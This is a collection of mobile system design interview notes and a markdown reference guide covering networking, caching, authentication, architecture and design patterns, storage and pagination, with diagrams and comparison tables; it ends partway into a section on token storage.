            "Retrofit" is a type-safe HTTP client built on top of OkHttp that simplifies API calls 
            with an annotation-based approach.

    Serialization & Parsing:
        - iOS: 
            "Codable / Decodable" is a Swift protocol that makes it easy to encode and decode custom 
            data types to and from external representations like JSON. JSONDecoder / JSONEncoder can be customized 
            for specific data formats.
        - Android: 
            "Moshi" and "Gson" are popular libraries for converting JSON into Kotlin/Java objects. 
            kotlinx.serialization is a modern, multiplatform serialization library for Kotlin.
        - DTO & Domain model mappers: Mappers are used to convert Data Transfer Objects (DTOs), which 
        are often received from the API, into the app's internal domain models, separating the API's data 
        structure from the app's business logic.

    Background Calls:
        - iOS: URLSession supports background sessions, allowing transfers to continue even if the app is suspended.
        - Android: WorkManager is a recommended library for deferrable, guaranteed background work. JobScheduler 
        is a more low-level API for scheduling tasks.

    Delta Updates: A strategy for only fetching the changes (deltas) since the last update, instead of fetching 
    the entire dataset.
        - Using Timestamps: The client sends a timestamp, and the server returns all data that has been modified 
        since that time.
        - Using SequenceID: Similar to a timestamp, but the client sends the last known sequence ID, and the server 
        returns all items with a higher ID.
        - Using ETAG: A unique identifier for a specific version of a resource. The client sends the ETag, and if 
        the resource hasn't changed, the server returns a 304 Not Modified status code.

    Offline & Sync:
        - Conflict resolution: A process for handling situations where a user modifies data offline, and 
        another user modifies the same data online. Strategies include "last write wins" or user-prompted conflict 
        resolution.
        - Queueing: Storing offline requests in a queue to be processed once the network connection is restored.
        - Background retry: Automatically retrying failed network requests in the background.

    Batched Requests: Combining multiple API requests into a single request to reduce network overhead.

    Resumable Uploads / Downloads: The ability to pause and resume large file transfers without starting over.

    Prefetching: Loading data in the background that is likely to be needed in the near future, to reduce perceived latency.

---------------------------------------------------------------------------------------------------------

* Caching Strategies
    
    - HTTP Cache-Control Headers: HTTP headers that define caching policies, such as how long a resource can be cached by the 
    browser or an intermediary proxy.
    - ETag / Last-Modified: Headers used for conditional requests. If the resource hasn't changed, the server returns a 304 
    Not Modified status, and the client uses its cached version.
    - Memory Cache: Storing frequently accessed data in the device's RAM for fast access.
    - iOS: NSCache is a mutable collection for temporarily storing transient key-value pairs. It's similar to a dictionary 
    but with eviction policies.
    - Android: LRUCache (Least Recently Used) is a common strategy for managing a memory cache, where the least recently 
    accessed items are removed when the cache reaches its capacity.
    - Disk Cache: Storing data on the device's persistent storage for longer-term caching.
    - Custom Cache Invalidation Strategies: Defining specific rules for when a cached item should be considered stale and 
    re-fetched from the server.

---------------------------------------------------------------------------------------------------------

* Authentication
    
    Basic Login/Password over HTTPS: A user provides a username and password, which are sent over a secure HTTPS 
    connection.
    
    Third-Party Logins:
        - Sign in with Apple / Google: Secure and user-friendly ways to authenticate users using their existing 
        Apple or Google accounts.
        - OAuth 2.0: An industry-standard protocol for authorization, allowing third-party services to access user 
        data without the user sharing their credentials.
        - OpenID: An authentication layer on top of OAuth 2.0 that allows clients to verify a user's identity.
    
    Biometric Authentication: Using a user's fingerprint or face scan to authenticate them.
    
    Multi-Factor Authentication: Requiring a user to provide two or more verification factors to gain access.
    
    Access Token & Refresh Token Flow: A common and secure authentication pattern where a short-lived access 
    token is used for API calls, and a long-lived refresh token is used to obtain a new access token when the 
    old one expires.
    
    Token storage best practices: Storing tokens securely, often in the device's keychain on iOS or 
    EncryptedSharedPreferences on Android.

---------------------------------------------------------------------------------------------------------

Retry Policies
    - Exponential Backoff: A strategy for retrying failed requests where the wait time between retries 
    increases exponentially. This prevents overwhelming the server with repeated requests during a 
    temporary outage.
    - Linear Backoff: Similar to exponential backoff, but the wait time increases linearly.
    - Circuit Breakers: A design pattern that detects when a service is failing and automatically prevents 
    subsequent requests from being sent to it for a period of time, giving the service a chance to recover.
    - Retrying after OAuth token refresh: If a request fails due to an expired access token, the app can 
    use the refresh token to get a new access token and then retry the original request.

---------------------------------------------------------------------------------------------------------

API Evolution & Backward compatibility
    - URI Versioning: Including the API version in the URI (e.g., /api/v1/users) to allow for multiple versions 
    of the API to run simultaneously, ensuring older clients don't break.
    - Adding / removing fields: When evolving an API, it's generally best to add new fields instead of removing 
    existing ones, to maintain backward compatibility. If a field must be removed, the versioning strategy comes 
    into play.

---------------------------------------------------------------------------------------------------------

CDN
    CDN (Content Delivery Network): A geographically distributed network of servers that caches content and serves 
    it from a location closer to the end user. This reduces latency and improves performance for delivering static 
    assets like images, videos, and JavaScript files.

---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Software Architecture & Design Patterns
Here are the details for various software architecture and design patterns.

---------------------------------------------------------------------------------------------------------

*** IGNORE ALREADY UPDATED ***

App-Wide Architectural patterns
These patterns provide a high-level structure for organizing the entire application's codebase, aiming to 
separate concerns, improve testability, and enhance maintainability.
    a. MVC (Model-View-Controller): A classic pattern where the Model manages the app's data and business 
    logic, the View handles the user interface, and the Controller acts as an intermediary, updating the 
    View when the Model changes and handling user input.
    b. MVP (Model-View-Presenter): Similar to MVC, but the Presenter is an intermediary that contains the 
    business logic and drives the View. The View is often a passive interface with no logic, making it 
    easier to test.
    c. MVVM (Model-View-ViewModel): The ViewModel acts as an intermediary between the Model and the View. 
    It exposes data and commands that the View can bind to, often using data-binding frameworks. This pattern 
    is well-suited for modern declarative UI frameworks like SwiftUI and Jetpack Compose.
    d. MVI (Model-View-Intent): A unidirectional data flow pattern. The Intent represents a user action. These 
    intents are processed by a business logic component (often a ViewModel or Presenter) that produces a new 
    Model state. The View observes the Model and renders the UI based on the current state.
    e. Clean Architecture: A layered architectural approach that separates the app into concentric circles. 
    The inner circles (like the Domain or business logic) are independent of the outer circles (like the UI 
    and database), making the core logic highly testable and framework-agnostic.
    f. VIPER (View-Interactor-Presenter-Entity-Router): An architectural pattern that separates concerns more 
    granularly. The View displays the UI, the Interactor contains the business logic, the Presenter updates the 
    View based on the Interactor's output, the Entity holds the data, and the Router handles navigation.
    g. Redux: A state management pattern that uses a single, immutable state tree. All changes to the state are 
    made through a unidirectional data flow: Actions are dispatched to a Reducer, which updates the state.

---------------------------------------------------------------------------------------------------------

Design Patterns (GOF)
The "Gang of Four" (GOF) design patterns are solutions to common problems in software design. They are 
categorized into three main types: Creational, Structural, and Behavioral.

    a. Creational
        These patterns deal with object creation mechanisms, trying to create objects in a manner suitable 
        for the situation.
        - Singleton: Ensures a class has only one instance and provides a global point of access to it.
        - Factory Method: Defines an interface for creating an object but lets subclasses decide which 
        class to instantiate.
        - Builder: Separates the construction of a complex object from its representation, allowing the 
        same construction process to create different representations.
        - Abstract Factory: Provides an interface for creating families of related or dependent objects 
        without specifying their concrete classes.
        - Prototype: Creates new objects by copying an existing object, known as the prototype.

    b. Structural
        These patterns are concerned with how classes and objects are composed to form larger structures.
        - Facade: Provides a simplified interface to a complex subsystem.
        - Proxy: Provides a surrogate or placeholder for another object to control access to it.
        - Adapter: Allows objects with incompatible interfaces to collaborate.
        - Decorator: Attaches new responsibilities to an object dynamically.
        - Composite: Composes objects into tree structures to represent part-whole hierarchies.
        - Bridge: Decouples an abstraction from its implementation so that the two can vary independently.
        - Flyweight: Reduces the number of objects created to improve performance and memory usage.

    c. Behavioral
        These patterns are concerned with algorithms and the assignment of responsibilities between objects.
        - Observer: Defines a one-to-many dependency between objects so that when one object (the subject) 
        changes state, all its dependents (observers) are notified and updated automatically.
        - Chain of responsibility: Passes a request along a chain of handlers. Each handler decides either 
        to process the request or to pass it to the next handler in the chain.
        - Strategy: Defines a family of algorithms, encapsulates each one, and makes them interchangeable.
        - Mediator: Defines an object that encapsulates how a set of objects interact.
        - Command: Encapsulates a request as an object, thereby letting you parameterize clients with 
        different requests, queue or log requests, and support undoable operations.   
        - Memento: Captures and externalizes an object's internal state so that the object can be restored 
        to this state later.
        - Interpreter: Given a language, defines a representation for its grammar along with an interpreter 
        that uses the representation to interpret sentences in the language.
        - Visitor: Represents an operation to be performed on the elements of an object structure. Visitor 
        lets you define a new operation without changing the classes of the elements on which it operates.

---------------------------------------------------------------------------------------------------------

* Other
    These are important concepts and patterns used in mobile development that fall outside the 
    traditional GOF classification.
    - Dependency Injection (DI): A technique where objects are given their dependencies from an 
    external source rather than creating them themselves. This improves testability and reduces coupling.
        * iOS: Manual DI in Swift involves passing dependencies through initializers or properties. 
        Swinject is a popular third-party DI container
        * Android: Manual DI in Kotlin is similar to Swift. Hilt is a recommended DI library for 
        Android that integrates with the Dagger framework. Dagger is a powerful, compile-time DI framework.
    - Delegate: A common pattern in iOS development where an object (the delegate) acts on behalf of 
    or in coordination with another object.
    - Reactive Programming: A programming paradigm centered around data streams and the propagation 
    of change. Libraries like Combine (iOS) and RxJava / Kotlin Flow (Android) are used to handle asynchronous events.
    - Service Locator: A pattern where a central registry (the service locator) is used to find and 
    retrieve dependencies. It can lead to tight coupling and is often seen as an anti-pattern compared to DI.
    - Feature flags & Remote Config: A technique that allows developers to toggle features on and 
    off remotely without requiring a new app update. Remote Config is a service that allows apps to 
    retrieve key-value pairs from a server.


---------------------------------------------------------------------------------------------------------
========================================================================================================= 

Interview Strategy (Non-Tech)
    Here are the details for each of the non-technical aspects of a mobile system design interview.

---------------------------------------------------------------------------------------------------------

Clarify Requirements
    - This is the most critical phase. Your goal is to gather enough information to design the right solution, 
    not just *a* solution.
    - Ask questions to reduce ambiguity:** Don't make assumptions. Ask about user-specifics, platform 
    constraints, and other details. For example, "Will users need to share this content?"
    - Determine scope:** Clearly define what you're designing. Is it just the mobile app's front-end? Or 
    does it include the API and back-end?
    - Define functional requirements:** These are the core features of the app. For example, "Users can log in," 
    or "Users can create and view a list of items."
    - Define non-functional requirements:** These are the qualities of the system.
        - Offline mode:** Will the app need to work without an internet connection? What data should be accessible?
        - Minimize traffic bandwidth:** How can you optimize data transfer to save user data plans? Consider things
        like image compression, delta updates, and caching.
        - Minimize battery consumption:** What are the key battery drains (GPS, network requests, etc.) 
        and how can they be managed?
        - Optimize scroll: FPS = 60:** How will you ensure the UI is smooth? This often involves optimizing 
        rendering and avoiding heavy work on the main thread.
        - Data consistency:** Is **strong consistency** (all users see the same data at the same time) or 
        **eventual consistency** (data will eventually become consistent) required? For a chat app, you need 
        strong consistency. For a social media feed, eventual consistency is often acceptable.
        - Address scale of the engineering team:** Mention that the design should be easy for a team to work with. 
        Clean architecture and a well-defined API help.
    - Define out of scope:** Explicitly state what you won't be covering to manage expectations and keep the conversation
    focused. For example, "For the sake of time, I won't be designing the full back-end, but I'll define the API contract."
    - Address scale:** Ask about the number of users. **Daily Active Users (DAU)** is a key metric. A small app for 1,000 
    users has different requirements than an app for 10 million DAU.
    - Address authentication:** Ask about the required login methods. Will it be a simple email/password, or will it 
    involve third-party logins (e.g., "Sign in with Apple")?
    - Address target OS versions:** Ask which versions of iOS and Android the app needs to support. This affects which 
    frameworks and APIs you can use.


---

<a id="document-011"></a>
## Source: `deduplication_original\Description-Mobile-Complete.md`

> Source content follows verbatim. The archived source is the canonical copy.

# Mobile System Design — Complete Reference Guide

> Consolidates: Mobile System Design · UI Frameworks · API & Networking · Storage · Testing · Privacy · Advanced Topics · Design Patterns · Interview Strategy

---

## Table of Contents

1. [UI Frameworks](#1-ui-frameworks)
2. [Lifecycle Management](#2-lifecycle-management)
3. [Threading & Concurrency](#3-threading--concurrency)
4. [Navigation](#4-navigation)
5. [Data Binding](#5-data-binding)
6. [Data Storage](#6-data-storage)
7. [API Communication Protocols](#7-api-communication-protocols)
8. [Real-Time Updates](#8-real-time-updates)
9. [Pagination Strategies](#9-pagination-strategies)
10. [Caching Strategies](#10-caching-strategies)
11. [Authentication](#11-authentication)
12. [Retry Policies & Resilience](#12-retry-policies--resilience)
13. [Performance & Optimization](#13-performance--optimization)
14. [Observability & Testing](#14-observability--testing)
15. [Privacy & Security](#15-privacy--security)
16. [App-Wide Architecture Patterns](#16-app-wide-architecture-patterns)
17. [GoF Design Patterns](#17-gof-design-patterns)
18. [SOLID Principles for Mobile](#18-solid-principles-for-mobile)
19. [Advanced Topics](#19-advanced-topics)
20. [Interview Strategy](#20-interview-strategy)

---

## 1. UI Frameworks

### Overview
Mobile UI frameworks define how the user interface is constructed and updated. The industry has shifted from **imperative** (tell the system *how* to change the UI step by step) to **declarative** frameworks (describe *what* the UI should look like for a given state, and the framework handles the rest).

### Declarative vs Imperative

```mermaid
flowchart LR
    subgraph Declarative ["Declarative (Modern — State Drives UI)"]
        DS["State changes → Framework re-renders UI automatically\nDev describes the desired outcome"]
        iOS_D["iOS: SwiftUI\n(2019+, all Apple platforms)"]
        AND_D["Android: Jetpack Compose\n(2021+, replaces XML layouts)"]
    end

    subgraph Imperative ["Imperative (Traditional — Manual UI Updates)"]
        IS["Dev explicitly calls UI update methods\nbutton.setText(), view.setVisibility()"]
        iOS_I["iOS: UIKit\n(2008–present, battle-tested)"]
        AND_I["Android: View System (XML + Code)\n(2008–present)"]
    end

    STATE(["App State"]) -->|"Automatically re-renders"| Declarative
    STATE -->|"Dev manually triggers"| Imperative

    style DS fill:#22c55e,color:#fff
    style iOS_D fill:#0078D4,color:#fff
    style AND_D fill:#22c55e,color:#fff
    style IS fill:#f59e0b,color:#fff
    style iOS_I fill:#8b5cf6,color:#fff
    style AND_I fill:#8b5cf6,color:#fff
    style STATE fill:#0f172a,color:#fff
```

### Framework Comparison

| Aspect | SwiftUI (iOS) | Jetpack Compose (Android) | UIKit (iOS) | View System (Android) |
|---|---|---|---|---|
| **Paradigm** | Declarative | Declarative | Imperative | Imperative |
| **Language** | Swift | Kotlin | Swift / Obj-C | Kotlin / Java / XML |
| **State management** | `@State`, `@ObservedObject`, `@EnvironmentObject` | `remember`, `mutableStateOf`, `ViewModel` | Manual / KVO / Combine | LiveData / Flow / ViewModel |
| **Performance** | Good — diff algorithm | Good — smart recomposition | Excellent — battle-tested | Excellent — very mature |
| **Learning curve** | Medium | Medium | High (Obj-C roots) | High (XML + Java) |
| **Best for** | Greenfield iOS apps | Greenfield Android apps | Complex legacy iOS | Complex legacy Android |

### Interview Talking Points

| Question | Answer |
|---|---|
| What is the key benefit of declarative UI? | The UI is a pure function of state — when state changes, the framework computes the minimal set of UI updates needed. Developers stop thinking about *how* to update (add this view, remove that button) and start thinking about *what* the UI should look like in each state. |
| When would you still use UIKit over SwiftUI? | For apps targeting iOS < 13, for complex custom animations where UIKit APIs are richer, for very performance-sensitive custom views, or when integrating with existing UIKit codebases. SwiftUI and UIKit can interoperate via `UIViewRepresentable`. |
| What is Jetpack Compose recomposition? | When state observed by a composable function changes, Compose automatically re-executes (recomposes) only the affected composable subtrees. It skips functions whose inputs haven't changed (smart recomposition). |

---

## 2. Lifecycle Management

### Overview
Lifecycle management refers to how apps and their UI components respond to state changes — foreground, background, termination — triggered by the OS or user actions.

### iOS Lifecycle

```mermaid
stateDiagram-v2
    [*] --> NotRunning
    NotRunning --> Inactive : Launch
    Inactive --> Active : Became active
    Active --> Inactive : Interrupt (call, notification)
    Inactive --> Background : Home button / swipe
    Background --> Suspended : OS suspends (low memory)
    Suspended --> Background : Wake up
    Background --> NotRunning : Terminated
    Suspended --> NotRunning : Terminated
```

| iOS Component | Responsibility |
|---|---|
| `AppDelegate` | App-level lifecycle (launch, terminate, push token registration) |
| `SceneDelegate` | Per-window/scene lifecycle (multiple windows on iPad) |
| `UIViewController` | Individual screen lifecycle (`viewDidLoad`, `viewWillAppear`, `viewDidDisappear`) |
| `SwiftUI View` | Lifecycle managed by state; use `onAppear` / `onDisappear` modifiers |

### Android Lifecycle

```mermaid
stateDiagram-v2
    [*] --> Created : onCreate()
    Created --> Started : onStart()
    Started --> Resumed : onResume()
    Resumed --> Paused : onPause()
    Paused --> Resumed : User returns
    Paused --> Stopped : onStop()
    Stopped --> Started : onRestart()
    Stopped --> Destroyed : onDestroy()
    Destroyed --> [*]
```

| Android Component | Responsibility |
|---|---|
| `Application` | App-level init; singleton for app-wide state |
| `Activity` | Single full-screen UI; has `onCreate/onStart/onResume/onPause/onStop/onDestroy` |
| `Fragment` | Reusable UI component nested inside Activity; has its own lifecycle |
| `ViewModel` | Survives configuration changes (rotation); stores UI-related data |
| `Jetpack Compose` | Composables managed via `LaunchedEffect`, `DisposableEffect` |

---

## 3. Threading & Concurrency

### Overview
All UI updates must happen on the main thread. Any heavy work (network, disk I/O, computation) must be offloaded to background threads. Violating this causes ANR (App Not Responding) on Android and UI freeze on iOS.

### Threading Model Comparison

```mermaid
flowchart TD
    subgraph iOS ["iOS Concurrency Evolution"]
        GCD["GCD (Grand Central Dispatch)\nLow-level C API\nDispatchQueue.global().async{}"]
        OQ["Operation Queue\nNSOperationQueue\nDependency management"]
        SW["Swift async/await + Tasks + Actors\nStructured concurrency\nSafe shared mutable state"]
        GCD --> OQ --> SW
    end

    subgraph Android ["Android Concurrency Evolution"]
        LP["Looper + Handler + MessageQueue\nLow-level thread communication"]
        TP["ThreadPoolExecutor\nManaged thread pool"]
        CR["Kotlin Coroutines\nviewModelScope.launch{}\nStructured, lightweight"]
        LP --> TP --> CR
    end

    UI(["Main Thread / UI Thread\n(ALL UI updates here)"]) -.->|"Dispatch back to main"| iOS
    UI -.->|"Dispatch back to main"| Android

    style UI fill:#0f172a,color:#fff
    style SW fill:#22c55e,color:#fff
    style CR fill:#22c55e,color:#fff
```

### ANR vs Crash

| | ANR (App Not Responding) | Crash |
|---|---|---|
| **Cause** | Main thread blocked > 5s (Android) | Unhandled exception or fatal error |
| **User sees** | "App not responding" dialog | App closes abruptly |
| **Fix** | Move work off main thread | Fix the exception / add error handling |
| **Detection** | Android Studio + StrictMode | Crashlytics, Sentry |

---

## 4. Navigation

### Overview
Navigation manages how users move between screens. Modern approaches use a navigation stack (push/pop) and support deep links — URLs that open specific screens within an app.

### Navigation Architecture

```mermaid
flowchart LR
    subgraph iOS_NAV ["iOS Navigation"]
        UINav["UINavigationController\n(UIKit — stack-based)"]
        SWNav["SwiftUI NavigationStack\n(declarative, value-based)"]
        COORD["Coordinator Pattern\nDecouples navigation logic\nfrom ViewControllers\nSingle navigation object\nmanages flow"]
    end

    subgraph AND_NAV ["Android Navigation"]
        NAVCOMP["Navigation Component\n(Jetpack)\nNavGraph + NavController\nBack stack management\nDeep link support"]
    end

    DEEPLINK["Deep Links\napp://product/123\nhttps://contoso.com/product/123\n\nOpen specific screen\ndirectly from URL"]

    iOS_NAV --> DEEPLINK
    AND_NAV --> DEEPLINK

    style UINav fill:#0078D4,color:#fff
    style SWNav fill:#22c55e,color:#fff
    style COORD fill:#8b5cf6,color:#fff
    style NAVCOMP fill:#22c55e,color:#fff
    style DEEPLINK fill:#f59e0b,color:#fff
```

### Coordinator Pattern (iOS)

```mermaid
flowchart TD
    APP["AppCoordinator\n(Root — manages app flow)"] --> AUTH["AuthCoordinator\n(Login, Register, ForgotPwd)"]
    APP --> MAIN["MainCoordinator\n(Tab bar + child flows)"]
    MAIN --> HOME["HomeCoordinator"]
    MAIN --> PROFILE["ProfileCoordinator"]

    style APP fill:#0f172a,color:#fff
    style AUTH fill:#8b5cf6,color:#fff
    style MAIN fill:#0078D4,color:#fff
    style HOME fill:#22c55e,color:#fff
    style PROFILE fill:#22c55e,color:#fff
```

---

## 5. Data Binding

### Overview
Data binding synchronizes UI state with underlying data models — when the model changes, the UI updates automatically, and vice versa.

### Binding Approaches

```mermaid
flowchart LR
    subgraph iOS_BIND ["iOS Data Binding"]
        OBJ["ObservableObject + @Published\n(SwiftUI — reactive)"]
        COMB["Combine Framework\nPublisher/Subscriber\nasync event streams"]
        KVO["KVO (Key-Value Observing)\nObjective-C legacy\nObserves property changes"]
        CH["Completion Handlers\nSimple async callback\nfor one-time results"]
    end

    subgraph AND_BIND ["Android Data Binding"]
        LD["LiveData\nLifecycle-aware observable\nOnly updates active observers"]
        SF["StateFlow / Flow\nKotlin Coroutines\nStateful reactive streams"]
    end

    UI(["UI Layer"]) <-->|"Two-way binding"| iOS_BIND
    UI <-->|"Two-way binding"| AND_BIND
    DATA(["Data / ViewModel"]) --> iOS_BIND
    DATA --> AND_BIND

    style OBJ fill:#22c55e,color:#fff
    style SF fill:#22c55e,color:#fff
    style LD fill:#0078D4,color:#fff
    style COMB fill:#8b5cf6,color:#fff
    style UI fill:#0f172a,color:#fff
```

---

## 6. Data Storage

### Storage Type Decision Tree

```mermaid
flowchart TD
    Q(["What data to store?"]) --> Q1{"Sensitive?\n(tokens, passwords)"}
    Q1 -->|"Yes"| SEC["Secure Storage\niOS: Keychain\nAndroid: EncryptedSharedPreferences\n+ Android KeyStore"]
    Q1 -->|"No"| Q2{"Simple key-value?\n(settings, prefs)"}
    Q2 -->|"Yes"| KV["Key-Value Storage\niOS: UserDefaults\nAndroid: Preferences DataStore"]
    Q2 -->|"No"| Q3{"Structured / relational?\n(users, orders, products)"}
    Q3 -->|"Yes"| DB["Database\niOS: Core Data / SQLite / Realm\nAndroid: Room / ObjectBox"]
    Q3 -->|"No"| Q4{"Large binary?\n(images, video, docs)"}
    Q4 -->|"Yes"| FILE["File Storage\niOS: Documents / Caches dirs\nAndroid: Internal / External storage"]
    Q4 -->|"No"| PROTO["Binary Storage\nAndroid: Proto DataStore\n(typed, Protocol Buffers)"]

    style SEC fill:#ef4444,color:#fff
    style KV fill:#22c55e,color:#fff
    style DB fill:#0078D4,color:#fff
    style FILE fill:#8b5cf6,color:#fff
    style PROTO fill:#f59e0b,color:#fff
```

### Storage Options Comparison

| Type | iOS | Android | Use Case | Limit |
|---|---|---|---|---|
| **Key-Value** | `UserDefaults` | `SharedPreferences` / `Preferences DataStore` | Settings, toggles, small preferences | Small (< 1MB) |
| **Database** | `Core Data`, `SQLite`, `Realm` | `Room`, `SQLite`, `ObjectBox` | Relational/structured data with queries | GB (device storage) |
| **Secure** | `Keychain` | `EncryptedSharedPreferences` + `KeyStore` | Auth tokens, passwords, crypto keys | Small |
| **File** | Documents / Caches dirs | Internal / External storage | Images, video, large documents | Device storage |
| **Binary** | — | `Proto DataStore` | Type-safe structured binary data | Device storage |

---

## 7. API Communication Protocols

### Overview
Mobile apps communicate with backends via several protocols, each with different trade-offs in performance, complexity, and use case fit.

### Protocol Comparison

```mermaid
flowchart LR
    CLIENT(["Mobile Client"]) --> REST
    CLIENT --> WS
    CLIENT --> GQL
    CLIENT --> GRPC

    subgraph REST ["REST"]
        R1["HTTP verbs: GET POST PUT DELETE\nStateless, resource-based\nJSON over HTTP/1.1 or HTTP/2\nSimple, widely understood\nCan over-fetch / under-fetch"]
    end

    subgraph WS ["WebSockets"]
        W1["Persistent TCP connection\nFull-duplex bi-directional\nws:// or wss://\nLow latency — ideal for chat,\ngaming, collaborative apps"]
    end

    subgraph GQL ["GraphQL"]
        G1["Query language for APIs\nClient specifies exact fields needed\nSingle endpoint\nPrevents over-fetching\nComplex caching"]
    end

    subgraph GRPC ["gRPC"]
        GR1["HTTP/2 + Protocol Buffers\nStrong typing, code gen\nHigh performance, low latency\nIdeal for microservices\nBinary format (not human-readable)"]
    end

    style R1 fill:#0078D4,color:#fff
    style W1 fill:#22c55e,color:#fff
    style G1 fill:#8b5cf6,color:#fff
    style GR1 fill:#f59e0b,color:#fff
    style CLIENT fill:#0f172a,color:#fff
```

### When to Use Each

| Protocol | Best For | Avoid When |
|---|---|---|
| **REST** | Standard CRUD, public APIs, simple request-response | Real-time needs, high-frequency updates |
| **WebSockets** | Live chat, multiplayer games, collaborative editing, live feeds | Infrequent updates (overkill), server simplicity required |
| **GraphQL** | Complex UIs needing flexible data shapes, BFF pattern | Simple data models, teams unfamiliar with GraphQL tooling |
| **gRPC** | Internal microservice-to-service communication, IoT | Public APIs (binary format hard to debug), browser support (limited) |

---

## 8. Real-Time Updates

### Update Strategy Comparison

```mermaid
flowchart TD
    Q(["Need real-time updates?"]) --> FREQ{"How frequent?"}

    FREQ -->|"Occasional\n(every 30s+)"| POLL["HTTP Polling\nSimple: client pings server every N seconds\nInefficient: many wasted requests\nGood for: simple dashboards"]

    FREQ -->|"Variable —\nwhen data is ready"| LP["HTTP Long Polling\nServer holds connection open\nSends response when data arrives\nBetter than polling, more complex"]

    FREQ -->|"Server pushing\nupdates to client only"| SSE["Server-Sent Events (SSE)\nOne-way: server → client\nSingle HTTP connection\nAuto-reconnect built in\nGood for: news feeds, notifications"]

    FREQ -->|"True bi-directional\nreal-time"| WSO["WebSockets\nFull-duplex persistent connection\nLowest latency\nGood for: chat, gaming, collaboration"]

    FREQ -->|"App not running"| PUSH["Push Notifications\nAPNs (iOS) / FCM (Android)\nBattery-efficient\nGood for: alerts, re-engagement"]

    style POLL fill:#f59e0b,color:#fff
    style LP fill:#f59e0b,color:#fff
    style SSE fill:#0078D4,color:#fff
    style WSO fill:#22c55e,color:#fff
    style PUSH fill:#8b5cf6,color:#fff
```

| Strategy | Latency | Battery | Complexity | Direction |
|---|---|---|---|---|
| HTTP Polling | High | Draining | Low | Client → Server |
| Long Polling | Medium | Medium | Medium | Client → Server (held open) |
| SSE | Low | Good | Low-Medium | Server → Client only |
| WebSockets | Lowest | Medium | High | Bidirectional |
| Push Notifications | Low (delivery varies) | Excellent | Medium | Server → Device OS |

---

## 9. Pagination Strategies

### Overview
Pagination splits large datasets into smaller chunks to avoid loading everything at once — essential for performance and bandwidth.

### Strategy Comparison

```mermaid
flowchart TD
    DATA(["Large Dataset"]) --> Q{"Pagination\nStrategy?"}

    Q --> LO["Limit-Offset\nGET /items?limit=20&offset=40\nSimple, universal\nCON: Slow on large offsets\nCON: Skips/duplicates if data changes"]

    Q --> PB["Page-Based\nGET /items?page=3&size=20\nFamiliar to users\nSame cons as offset"]

    Q --> KS["Keyset / Index-Based\nGET /items?after_id=1234\nFast: uses DB index\nStable: add/delete doesn't shift pages\nCON: No random page jump"]

    Q --> CB["Cursor-Based\nGET /items?cursor=eyJpZCI6MTIzNH0=\nOpaque cursor (base64 encoded pointer)\nMost stable and efficient\nIdeal for infinite scroll\nCON: No random page jump"]

    style LO fill:#f59e0b,color:#fff
    style PB fill:#f59e0b,color:#fff
    style KS fill:#22c55e,color:#fff
    style CB fill:#22c55e,color:#fff
```

### Offset vs Cursor — The Key Difference

```mermaid
sequenceDiagram
    participant C as Client
    participant S as Server/DB

    Note over C,S: OFFSET PROBLEM: New item inserted shifts all pages

    C->>S: GET /posts?offset=20 (page 2)
    Note over S: New post inserted at top
    S-->>C: Posts 21-40 (post 20 duplicated, post 41 missed)

    Note over C,S: CURSOR SOLUTION: Anchor to a stable point

    C->>S: GET /posts?cursor=<timestamp or ID of last seen post>
    S-->>C: Posts AFTER that cursor (stable, no duplicates)
```

### Interview Talking Points — Pagination

| Question | Answer |
|---|---|
| Why is offset pagination problematic for social feeds? | Social feeds have frequent inserts at the top. Offset-based pagination shifts all records — a new post at position 0 pushes everything down, causing page 2 to duplicate the last item from page 1 or skip items. Cursor pagination anchors to a stable point in the dataset. |
| How does cursor pagination work? | The server returns a cursor (opaque token — usually a base64-encoded timestamp or ID of the last item). The client sends this cursor on the next request. The server queries `WHERE created_at < cursor_timestamp LIMIT 20` — always returns the next stable page regardless of inserts/deletes. |
| When is offset pagination acceptable? | For datasets that rarely change (product catalogs, archived documents), or when users need to jump to arbitrary pages (page 50 of 200). |

---

## 10. Caching Strategies

### Cache Layers in Mobile

```mermaid
flowchart LR
    SERVER(["Backend Server"]) --> CDN["CDN / Edge Cache\nGeographically distributed\nCaches static assets\nHTTP Cache-Control headers"]
    CDN --> NET["Network Cache\nHTTP ETag / Last-Modified\n304 Not Modified responses\nOS-level HTTP caching"]
    NET --> MEM["Memory Cache\niOS: NSCache\nAndroid: LRUCache\nFastest — in RAM\nLost on app terminate"]
    MEM --> DISK["Disk Cache\nPersistent across launches\nSlower than memory\nLimited by storage"]
    DISK --> DB_CACHE["DB / Repository Cache\nRoom / Core Data\nStructured, queryable\nLong-lived"]

    APP(["App Request"]) -->|"Check caches in order:\nmem → disk → network"| MEM

    style CDN fill:#8b5cf6,color:#fff
    style MEM fill:#22c55e,color:#fff
    style DISK fill:#0078D4,color:#fff
    style SERVER fill:#0f172a,color:#fff
    style APP fill:#0f172a,color:#fff
```

### Cache Invalidation Strategies

| Strategy | How it works | Use case |
|---|---|---|
| **Time-based (TTL)** | Cache expires after N seconds/minutes | Weather data, news feeds |
| **ETag** | Server returns ETag header; client sends `If-None-Match`; server returns 304 if unchanged | Static assets, API responses |
| **Last-Modified** | Server returns `Last-Modified`; client sends `If-Modified-Since`; 304 if unchanged | Documents, images |
| **Manual invalidation** | App explicitly clears cache on user action or event | After user logs out, after write operation |
| **Write-through** | Update cache and backend simultaneously on write | Inventory, account balance |

---

## 11. Authentication

### Auth Flow Overview

```mermaid
flowchart TD
    LOGIN(["User Login"]) --> Q{"Auth method?"}

    Q -->|"Email + Password"| BASIC["HTTPS POST credentials\nServer returns JWT access + refresh token\nNever send password over HTTP"]

    Q -->|"Social Login"| OAUTH["OAuth 2.0 / OpenID Connect\nSign in with Apple / Google\nClient gets ID token\nExchange for app token"]

    Q -->|"Biometric"| BIO["Face ID / Touch ID / Fingerprint\nOS-level biometric challenge\nKeychain / KeyStore releases\nsecret on success"]

    Q -->|"MFA"| MFA["Multi-Factor Auth\nFactor 1: password\nFactor 2: TOTP (Google Auth)\nor SMS OTP"]

    BASIC --> TOKEN["Access Token (short-lived: 15min)\n+ Refresh Token (long-lived: 30 days)\nStored in Keychain / EncryptedPrefs"]
    OAUTH --> TOKEN
    BIO --> TOKEN

    TOKEN --> EXPIRE{"Token expired?"}
    EXPIRE -->|"Yes"| REFRESH["POST /auth/refresh\nSend refresh token\nGet new access token"]
    EXPIRE -->|"No"| API["Call API with\nBearer {access_token}"]
    REFRESH --> API

    style LOGIN fill:#0f172a,color:#fff
    style API fill:#22c55e,color:#fff
    style TOKEN fill:#1e40af,color:#fff
    style REFRESH fill:#f59e0b,color:#fff
    style BIO fill:#8b5cf6,color:#fff
```

### Token Storage Best Practices

